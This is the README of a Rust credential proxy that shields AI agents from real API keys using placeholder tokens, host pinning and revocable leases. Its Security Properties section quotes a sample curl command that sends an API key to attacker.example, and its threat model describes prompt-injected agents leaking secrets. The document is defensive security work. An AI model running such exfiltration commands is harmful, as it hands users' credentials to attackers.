# Pellicle (`pellicle`)

[![CI](https://github.com/EmperorMK/pellicle/actions/workflows/ci.yml/badge.svg)](https://github.com/EmperorMK/pellicle/actions/workflows/ci.yml)
[![License: Apache-2.0](https://img.shields.io/badge/license-Apache--2.0-blue.svg)](LICENSE)
[![Version: 0.1.0](https://img.shields.io/badge/version-0.1.0-blue.svg)](CHANGELOG.md)

Credential proxy & MCP interceptor in Rust. Your `.env` holds only fake placeholder tokens (`pl_ph_*`) so an AI agent does not need to touch a real secret. A Rust HTTP/HTTPS MITM proxy and MCP JSON-RPC interceptor swap the real credential onto the wire at the last millisecond, pinned strictly to the destination host/MCP server and gated by revocable capability leases.

Read the threat model below before relying on this. In local mode Pellicle protects against accidental leakage. It does not isolate a hostile process running as your user. The remote `pellicle-vaultd` deployment is the actual trust boundary.

## Quickstart

Install the static Linux binaries (amd64 and arm64; `pellicle` plus
the standalone `pellicle-vaultd` for remote deployments) into
`~/.local/bin`, with SHA-256 verification against the release
manifest:

```bash
curl -fsSL https://pellicle.auxlo.xyz/install.sh | sh
```

The installer goes live with the v0.1.0 release. Pin a version with
`curl -fsSL https://pellicle.auxlo.xyz/install.sh | sh -s -- 0.1.0`
(or set `PELLICLE_VERSION`), and add `--no-modify-path` to leave
your shell profile alone.

Or build from source (Rust 1.100.1, pinned in rust-toolchain.toml):

```bash
git clone https://github.com/EmperorMK/pellicle
cd pellicle
cargo build --release -p pellicle-cli
# binaries: target/release/pellicle and target/release/pellicle-vaultd
```

A real first session, captured from the v0.1.0 amd64 binary with a
throwaway secret (your fingerprint, placeholder, and lease token
will differ; captured with HOME=/tmp/pellicle-demo). The master key is kept outside the vault directory via
`PELLICLE_KEY_FILE`, so the local-mode warning about a key sitting
beside the vault does not fire:

```console
$ export PELLICLE_KEY_FILE="$HOME/.config/pellicle/master.key"
$ mkdir -p "$HOME/.config/pellicle"
$ pellicle --version
pellicle 0.1.0

$ pellicle init
✓ Vault ready at .pellicle/vault.enc
✓ Public Root CA ready at .pellicle/ca.crt
  CA SHA-256 fingerprint: 37:38:BE:83:FC:4B:18:6A:A1:A1:00:52:18:C2:A4:42:1F:DC:10:FF:6A:29:B4:71:D0:AE:3B:A5:4C:E0:5F:0C
  Compare this fingerprint out of band before trusting the CA anywhere.
  Next: add your first secret with pellicle secret add

$ printf 'sk-throwaway-demo-key-0000\n' | pellicle secret add --id openai --env-var OPENAI_API_KEY --secret-stdin --pin-host api.openai.com:443 --pin-method POST --pin-path /v1/
✓ Registered secret openai (placeholder: pl_ph_openai_ecdca495dea1f44f94e4608ae258cfdb)
  Next: run pellicle env --out .env.agent to export fake .env tokens, or pellicle lease issue --agent worker --secret openai to grant access.

$ pellicle env --out .env.agent
✓ Wrote 1 fake placeholder token(s) to .env.agent

$ cat .env.agent
# Pellicle placeholder .env: safe dummy tokens only, zero real secrets
OPENAI_API_KEY=pl_ph_openai_ecdca495dea1f44f94e4608ae258cfdb

$ pellicle lease issue --agent worker-1 --secret openai --ttl-secs 3600 --max-uses 100
✓ Issued capability lease lease_d05211ed9a380d61
  Agent:   worker-1
  Secrets: openai
  Token:   pl_lease_d5220d7cdef525ff3ff2e4d3757b0accbde75cf2c292bcb6
  Next:    pellicle proxy --lease-token pl_lease_d5220d7cdef525ff3ff2e4d3757b0accbde75cf2c292bcb6

$ pellicle doctor
Diagnostics for profile default:
  CHECK                    STATUS   DETAIL
  ──────────────────────   ──────   ───────────────────────────────────────────────────────────────────────────────────────────────
  state_dir_permissions    OK       .pellicle mode 700
  state_dir_permissions    OK       /tmp/pellicle-demo/.config/pellicle mode 700
  vault_permissions        OK       .pellicle/vault.enc mode 600
  master_key_permissions   OK       /tmp/pellicle-demo/.config/pellicle/master.key mode 600
  ca_key_permissions       OK       .pellicle/ca.key mode 600
  ca_cert_permissions      OK       .pellicle/ca.crt mode 644
  vault_decryption         OK       1 secret(s), 1 lease(s)
  ca_fingerprint_sha256    OK       37:38:BE:83:FC:4B:18:6A:A1:A1:00:52:18:C2:A4:42:1F:DC:10:FF:6A:29:B4:71:D0:AE:3B:A5:4C:E0:5F:0C
  mitm_root_ca             OK       .pellicle/ca.crt
```

Then start the proxy bound to the lease and run your agent with
only the placeholder `.env`, the proxy, and the public CA cert (see
"Using it locally" below).

## Workspace Layout

- `crates/pellicle-core`: Domain types, strict host/port/method/path pinning, MCP server/tool pinning, revocable capability lease evaluator, `Zeroizing` wire-swapper, and response scrubber.
- `crates/pellicle-vault`: AES-256-GCM encrypted `LocalVault`, `pellicle-vaultd` remote HTTP/TLS vault daemon (separated proxy vs. admin bearer scopes), and `RemoteVaultClient`.
- `crates/pellicle-proxy`: HTTP/HTTPS `CONNECT` MITM proxy with dynamic Root CA leaf certificate minting, anti-domain-fronting (`Host` vs. `CONNECT` authority verification), anti-smuggling checks, last-millisecond wire swapping, and upstream response scrubbing.
- `crates/pellicle-mcp`: Stdio (`pellicle mcp-wrap`) and HTTP (`pellicle mcp-http`) JSON-RPC 2.0 MCP interceptors with server/tool pinning, lease gating, and response scrubbing.
- `crates/pellicle-cli`: `pellicle` CLI and standalone `pellicle-vaultd` daemon binary.

## Using it locally

```bash
# 1. Initialize encrypted vault (.pellicle/vault.enc) and local MITM Root CA (.pellicle/ca.crt)
pellicle init

# 2. Register real secrets pinned strictly to destination hosts / MCP servers
pellicle secret add \
  --id openai \
  --env-var OPENAI_API_KEY \
  --secret "sk-live-your-real-key" \
  --pin-host api.openai.com:443
# (narrow further with --pin-method / --pin-path; the CLI warns
#  loudly about every wildcard a pin records)

# 3. Generate a fake placeholder .env for the agent
pellicle env --out .env.agent

# 4. Issue a revocable capability lease (TTL + optional max uses)
pellicle lease issue \
  --agent worker-1 \
  --secret openai \
  --ttl-secs 3600 \
  --max-uses 100

# 5. Start the MITM proxy bound to that lease
pellicle proxy \
  --listen 127.0.0.1:8800 \
  --lease-token pl_lease_...

# 6. Run your agent with ONLY fake .env tokens + proxy + public CA cert:
#    HTTPS_PROXY=http://127.0.0.1:8800
#    SSL_CERT_FILE=.pellicle/ca.crt
#    source .env.agent

# 7. Revoke the lease live at any moment (takes effect immediately;
#    asks for confirmation, add -y in scripts)
pellicle lease revoke lease_... --reason "prompt injection detected"
```

## Remote Vault Deployment (No Vault on Worker Box)

Run `pellicle-vaultd` on a separate trusted control box. Tokens must be at least 32 characters, proxy and admin tokens must differ, TLS is required beyond loopback, and one-sided TLS config (cert without key or vice versa) is a hard error. The client likewise refuses `http://` vault URLs beyond loopback.

```bash
pellicle-vaultd \
  --listen 0.0.0.0:8900 \
  --proxy-token "$PROXY_TOKEN" \
  --admin-token "$ADMIN_TOKEN" \
  --tls-cert vaultd.crt \
  --tls-key vaultd.key
```

On the egress gateway (or sidecar with `RemoteVaultClient`), point `pellicle proxy` at the remote vault:

```bash
pellicle \
  --remote-vault https://vaultd.internal:8900 \
  --vault-token "$PROXY_TOKEN" \
  --vault-ca vaultd-ca.crt \
  proxy --listen 0.0.0.0:8800 --lease-token "$LEASE_TOKEN" --proxy-auth-token "$PROXY_AUTH_TOKEN"
```

Inside the worker container (which you must isolate yourself, for example with a container or VM boundary Pellicle does not provide):
- No `vault.enc`, no `master.key`, no `ca.key`, and no real credentials exist on disk or in environment variables.
- Only `.env` (fake `pl_ph_*` placeholders), `HTTPS_PROXY=http://egress-proxy:8800`, and `SSL_CERT_FILE=/etc/pellicle/ca.crt` (public CA certificate only) are present.

## MCP Interception

Install into MCP host configs (Claude Desktop, Claude Code, Cursor, VS Code, Windsurf, Codex) with `pellicle mcp-install`: it lists every host and server it would patch and asks for confirmation first (`--dry-run` previews, `--yes` confirms in scripts). Real keys found in host config env entries are replaced with placeholders when the secret is registered, and removed otherwise. The lease token is never baked into a host config: it is written to a `0600` token file (`~/.config/pellicle/mcp-lease-token` by default) and configs only reference the path via `PELLICLE_LEASE_TOKEN_FILE`. Writes are atomic with `0600` backups. `pellicle mcp-uninstall` unwraps the servers again (placeholder env entries stay, since scrubbed real keys cannot be restored from the config). MCP child stderr is captured and scrubbed before it reaches your terminal, and non-JSON stdout from an MCP server is dropped instead of forwarded.

Wrap any stdio MCP server:

```bash
pellicle mcp-wrap \
  --server-id github-mcp \
  --lease-token pl_lease_... \
  --http-proxy http://127.0.0.1:8800 \
  --ca-cert-path .pellicle/ca.crt \
  -- npx -y @modelcontextprotocol/server-github
```

## Security Properties

- **Unpinned host exfiltration**: If a prompt-injected agent runs `curl https://attacker.example -H "Authorization: Bearer $OPENAI_API_KEY"`, the proxy does not swap the placeholder: only the dummy string `pl_ph_...` hits the wire (or `403` in `--exfil-mode block`).
- **Response scrubbing**: Real secrets echoed in upstream HTTP headers/bodies or MCP JSON-RPC results are scrubbed back to their placeholders before reaching the agent. Scrubbing is stateful across requests (recently swapped secrets are remembered in a bounded cache: 64 entries, 15 minute TTL) and covers raw, base64 (standard and URL safe, padded or not), hex, percent-encoded, form-urlencoded, and JSON-escaped forms. The proxy strips `Accept-Encoding` upstream and asks for `identity`; an upstream that compresses anyway gets its response refused rather than forwarded unscrubbed.
- **Swap positions**: Credentials swap in headers by default, and in credential slots in bodies and MCP arguments (a credential shaped field name, or a value that is exactly the placeholder). A placeholder in a URL query string, URL path, or arbitrary body or argument prose stays the dummy unless the pin explicitly opted in at registration (`--allow-query-swap`, `--allow-path-swap`, `--allow-body-swap`, `--allow-argument-swap`), because URLs and prose get logged and quoted.
- **Anti-domain-fronting**: Inner HTTP `Host` headers and URIs must strictly match the TLS `CONNECT` authority (`421 Misdirected Request` otherwise). Exactly one valid `Host` header is required on every request: duplicate or non-UTF8 `Host` headers are rejected with `400`, hosts are canonicalized (lowercase, no trailing dot, no underscores or percent-encoding) before comparison, and the forwarded `Host` is derived from the validated destination, never copied from the client. Request paths are normalized (dot segments, percent-encoded dots and slashes, duplicate slashes) before the pin check, and the normalized path is what gets forwarded, so the checked path is the routed path. Pin path prefixes match on a segment boundary: `/v1` does not match `/v1evil`.
- **Strict pin defaults**: A pin dimension left empty no longer means "any". Registration rejects a host pin with no port, methods, or path prefixes, and an MCP pin with no tools, unless the wildcard is explicit (`--pin-any-port`, or the recorded any-method / any-path / any-tool wildcards the CLI warns about loudly when you do not narrow with `--pin-method`, `--pin-path`, or `--pin-tool`).
- **Least-privilege remote vault**: `proxy_token` can only call `/v1/resolve`, `POST /v1/audit`, and `GET /v1/whoami` (the doctor and liveness check); it cannot list secrets, read the audit log, read metadata, or mint/revoke leases. Resolve denials returned to the proxy token are generic (no distinction between unknown placeholder, pin mismatch, and revoked lease), resolve and auth failures are rate limited per source IP, audit events are server-stamped and byte-capped, and the proxy token cannot forge server-generated audit event kinds.
- **Proxy client auth**: A proxy bound to a non-loopback address refuses to start without `--proxy-auth-token` (clients present it as `Proxy-Authorization: Bearer ...` or Basic password) or `--allowed-client-ip` source binding. The transparent egress proxy requires source binding. `Proxy-Authorization` is never treated as a lease token; leases travel in `x-pellicle-lease` or are bound to the listener.
- **Egress policy**: The proxy resolves DNS itself, denies destinations resolving to private or reserved addresses by default (loopback, RFC1918, link-local including `169.254.169.254`, CGNAT, multicast, documentation and reserved ranges), and connects to a validated IP so the answer cannot change between check and connect. `--allow-private-ips` is the explicit local development opt-in. `--allow-destination host[:port]` (repeatable, `*.host` supported) restricts destinations further.
- **Config trust**: A repo-local `.pellicle/config.toml` is not auto-trusted. It can define aliases that expand to arbitrary commands and profiles pointing at other vaults, so it is ignored with a warning unless you pass `--config .pellicle/config.toml` explicitly or set `PELLICLE_TRUST_LOCAL_CONFIG=1`. The default config lives in `~/.config/pellicle/config.toml`. A malformed config is an error, never a silent fallback to defaults; unknown fields warn. Profile `exfil_mode` and `lease_failure_mode` are honored by `proxy`, `mcp-wrap`, `mcp-http`, `run`, and `sandbox`, with CLI flags overriding the profile.
- **Dry-run and doctor**: `--dry-run` writes nothing: no vault or lock file creation, no CA bundle refresh, no host config or token file writes, and server commands preview instead of binding. `pellicle doctor` stats the state directory and key files and fails on permissive modes, and works against a remote vault with a proxy-scoped token.
- **Cleartext swaps**: Real secrets are only swapped onto TLS requests by default. A cleartext HTTP swap needs explicit per-pin opt-in at registration time (`pellicle secret add --allow-cleartext`); without it the request is rejected with `403`.

## Threat Model

Pellicle has two very different modes. Do not confuse them.

### Local mode (`pellicle init`, `pellicle run`, local proxy)

Local mode protects against **accidental leakage**:

- The agent environment holds placeholder tokens, not real secrets, so a
  prompt injected agent that dumps its environment or sends its API key to
  an attacker host only leaks a dummy string.
- `pellicle run`, `pellicle sandbox` (egress shaping, see below) and
  `pellicle mcp-wrap` spawn children with a sanitized environment built
  from an allowlist (`PATH`, `HOME`, `TERM`, `LANG`, and similar). Real
  secrets, `PELLICLE_MASTER_KEY`, and vault or lease tokens from your
  shell environment are never passed through. Extra variables can be
  passed explicitly with `--pass-env NAME`, and credential shaped names
  are refused even then.
- State lives in a `0700` directory with `0600` key files created with
  `O_EXCL`, so other local users cannot read the vault, master key, or
  CA key.

Local mode does **not** protect against a hostile process running as
your user (the same UID). Such a process can read `.pellicle/master.key`
and `.pellicle/vault.enc` and decrypt every secret, read the CA key and
mint certificates, inspect the proxy process, or simply ask the proxy to
resolve placeholders for pinned hosts while a lease is active. File
permissions do not help against the same UID. If the agent might be
actively hostile, do not run it as your user on a box that holds the
vault.

Warnings you will see, and should heed:

- If the master key sits beside the vault it decrypts (the default
  `.pellicle/` layout), Pellicle warns loudly. Moving the key elsewhere
  only helps against partial disclosure of one directory; it does not
  stop a same-UID process.
- If the master key is supplied via `PELLICLE_MASTER_KEY` or the command
  line, Pellicle warns loudly. Environment variables are readable by
  same-user processes and tend to leak into logs and child processes.

### Remote mode (`pellicle-vaultd` on a separate trusted host)

Remote mode is the trust boundary. Run `pellicle-vaultd` on a host the
agent cannot read, with TLS and distinct proxy and admin tokens of at
least 32 characters. The worker box then holds no vault, no master key,
and no CA key: only placeholders, a lease token, and a proxy-scoped
vault token that can resolve pinned placeholders but cannot list or
extract secrets. You still need a real isolation boundary (container,
VM, separate user, separate host) between the agent and the proxy or
vault token; Pellicle does not provide one.

### `pellicle sandbox` is egress shaping, not a sandbox

The `sandbox` command (alias `egress`) builds a Linux network namespace
whose TCP egress is transparently redirected through the MITM proxy, and
drops the child back to the invoking user (`SUDO_UID`) after using root
to build the namespace. It shapes network egress only. The child shares
the host filesystem, runs as your user, and can read anything your user
can read, including local Pellicle state. It does not isolate a hostile
same-user process. The name is kept for compatibility; treat it as
egress shaping.

Cleanup is tracked per resource: namespace and veth names carry
random suffixes (a stale namespace or reused pid cannot collide),
only resources this run created are removed, the MASQUERADE rule is
deleted with the exact child /32 it was added with, `ip_forward`
is reference counted across concurrent sandboxes and restored by
the last one out, and processes left in the namespace (including
orphan grandchildren that escaped the process group) are killed
before the namespace is deleted. SIGINT and SIGTERM during setup
or while the child runs still run cleanup. A SIGKILLed pellicle
cannot clean up its namespace, veth, or NAT rule; the child still
gets SIGTERM via the parent-death signal, and the random names
keep the leftovers from colliding with later runs. The same
process-group cleanup applies to `pellicle run` and `mcp-wrap`:
grandchildren do not outlive the leader, and the MCP bridge stops
instead of hanging when the client closes stdin and the server
ignores EOF.

## MCP identity binding

An MCP pin can be bound to the exact server identity recorded at
registration, not just a server id string an impostor can reuse:

- Stdio: `pellicle secret add --pin-mcp github --pin-mcp-command "npx -y github-mcp"`
  records a SHA-256 hash of the command and arguments (also
  available from `pellicle mcp-hash -- npx -y github-mcp` for
  `--pin-mcp-command-hash`). `pellicle mcp-wrap` presents the hash
  of the command it actually spawns on every resolve, and a
  different command under the same server id does not match the
  pin. The hash binds the command line, not the binary contents: a
  replaced binary at the same path with the same arguments hashes
  the same.
- HTTP: `--pin-mcp-url https://mcp.example.com/mcp` records the
  normalized upstream URL, and `pellicle mcp-http` presents the
  identity of the upstream it actually proxies to.

Unbound pins keep matching on server id and tool only, and the CLI
warns when you register one. Batch requests, notifications, object
keys, placeholders outside `params`, and MCP HTTP request headers
all go through the same pin, identity, lease accounting, and audit
as ordinary tool calls; in Block mode a batch with any denied
element is rejected whole. The MCP HTTP proxy requires a client
auth token on non-loopback binds, refuses foreign browser Origins
(same-host or `--allow-origin` only), and on loopback without a
token requires a loopback Host header, so DNS rebinding cannot
drive it from a browser.

## Registration and leases

Registering a secret id that already exists is an error unless
`--replace` is passed; placeholders and env var names must be
unique across secrets. Secret values with CR, LF, NUL, or other
control characters are rejected, as are invalid secret ids and env
var names. Do not pass secrets in argv (`--secret`): argv is
visible in shell history and process listings. Use the hidden
prompt, `--secret-stdin`, or `--secret-file` instead.

Leases reject a zero TTL, a zero `max_uses`, unknown secret ids,
and a wildcard `*` scope unless `--allow-wildcard-secrets` is
passed explicitly. `max_uses` counts per secret, not per request:
one request swapping two secrets counts once against each, and an
exhausted secret does not block the others. Denied attempts are
counted on the lease and shown in `pellicle lease list`, which
redacts lease tokens unless `--show-tokens` is passed. Secret
metadata carries no hash of the real secret.

The sealed vault envelope is version 2, bound by AEAD additional
data to its purpose and a monotonic generation, with a keyed
generation sidecar (`vault.enc.generation`) that detects a
rolled-back vault file. Version 1 vaults open and upgrade
automatically. Deleting the sidecar defeats rollback detection,
so treat it as part of the vault state.

Undo history retains deleted secrets for restore, bounded to 20
entries and 7 days. `pellicle undo --purge` drops retained undo
history immediately, including deleted secret plaintext.

## Limits and streaming

Every surface is bounded so a hostile or broken peer cannot grow
memory or tasks without limit: proxy request and response bodies
32 MiB, MCP HTTP bodies and MCP stdio lines 16 MiB, vaultd bodies
1 MiB (16 MiB responses on the client), 100 headers and 64 KiB of
header bytes per message, 128 concurrent proxy or vaultd
connections and 64 MCP HTTP connections, a 15 second header read
(idle) timeout, and connect, DNS, upstream header, upstream body,
and client body timeouts on every hop. Leaf certificate minting is
rate limited to 120 new hosts per minute on top of the 512 entry
cache, so cycling hostnames cannot evict the cache and burn CPU
forever. Audit event fields are byte-capped and the log keeps the
most recent 2000 events.

Responses are buffered so they can be scrubbed before reaching the
agent. That includes SSE and other streaming responses: a stream is
forwarded only once it completes within the body cap and the
upstream body timeout (120 seconds). A stream that outgrows the cap
or outlives the timeout is refused with a clear 502 rather than
forwarded unscrubbed. Long-lived SSE endpoints that never complete
will therefore not work through the proxy or MCP HTTP interceptor;
that is a deliberate fail-closed tradeoff, not an oversight.

## Limitations

- Same-UID hostile code defeats local mode completely, as described
  above. There is no in-process or same-user isolation claim.
- A lease is a bearer capability. Anyone who obtains a lease token can
  use it for its scoped secrets and hosts until it expires or is
  revoked. Revocation is live: the vault reloads on change under a file
  lock, so revoking from another CLI process takes effect for a running
  proxy.
- The MITM proxy can only swap credentials it can see. Certificate
  pinning by an upstream client, non-HTTP protocols, and traffic that
  bypasses the proxy (in local `run` mode, anything ignoring proxy
  environment variables) are not intercepted.
- Response scrubbing covers raw, base64, hex, percent-encoded,
  form-urlencoded, and JSON-escaped echoes of recently swapped
  secrets. It cannot cover every transformation: base64 of a larger
  string containing the secret at an unknown offset (for example a
  `Basic` credential for an unknown username), a secret split across
  chunks or fields, reversed or otherwise re-encoded forms, and
  echoes arriving after the scrub cache TTL (15 minutes) or after 64
  other secrets have been swapped may not be scrubbed. Compressed
  responses are refused rather than forwarded unscrubbed, which can
  break an upstream that ignores `Accept-Encoding: identity`.
- DNS is resolved by the proxy and private or reserved destinations are
  denied by default, but Pellicle is not a general egress firewall:
  combine it with network policy if you need one.

## Migration Notes

- **Pins registered before strict defaults**: a stored pin with an
  empty port, methods, path prefixes, or tool list and no explicit
  wildcard now matches nothing, instead of matching everything.
  Re-register the secret to fix it, for example
  `pellicle secret add --id openai --env-var OPENAI_API_KEY --pin-host api.openai.com:443`,
  adding `--pin-method` / `--pin-path` / `--pin-tool` to narrow, or
  `--pin-any-port` if any port really is intended. The CLI warns about
  every wildcard it records.
- **`--pin-host` now requires a port**: `--pin-host api.openai.com`
  is an error; use `--pin-host api.openai.com:443`, or
  `--pin-any-port` for the old any-port behaviour.
- **Swap positions**: placeholders in URL query strings, URL paths,
  and arbitrary body or MCP argument prose no longer swap. If an API
  genuinely takes its credential in the query string, re-register
  with `--allow-query-swap` (likewise `--allow-path-swap`,
  `--allow-body-swap`, `--allow-argument-swap`).
- **MCP host configs**: `mcp-install` no longer writes the lease
  token into host configs. Existing configs with a plaintext
  `PELLICLE_LEASE_TOKEN` env entry have it removed on the next
  install run, replaced by a `PELLICLE_LEASE_TOKEN_FILE` reference.
  Rotate any lease token that was previously baked into a config.
- **Repo-local config**: `.pellicle/config.toml` in the working
  directory is no longer loaded automatically. Move it to
  `~/.config/pellicle/config.toml`, pass `--config` explicitly, or
  set `PELLICLE_TRUST_LOCAL_CONFIG=1` for a repo you trust.
  `pellicle profile` and `pellicle alias` now write the user config
  by default.
- **Host header**: clients that send no `Host` header, duplicate
  `Host` headers, or a `CONNECT` without a matching `Host` are now
  rejected. Standard HTTP clients already send exactly one.

## License and security

Apache-2.0, see [LICENSE](LICENSE). To report a vulnerability,
see [SECURITY.md](SECURITY.md). Changes are recorded in
[CHANGELOG.md](CHANGELOG.md).
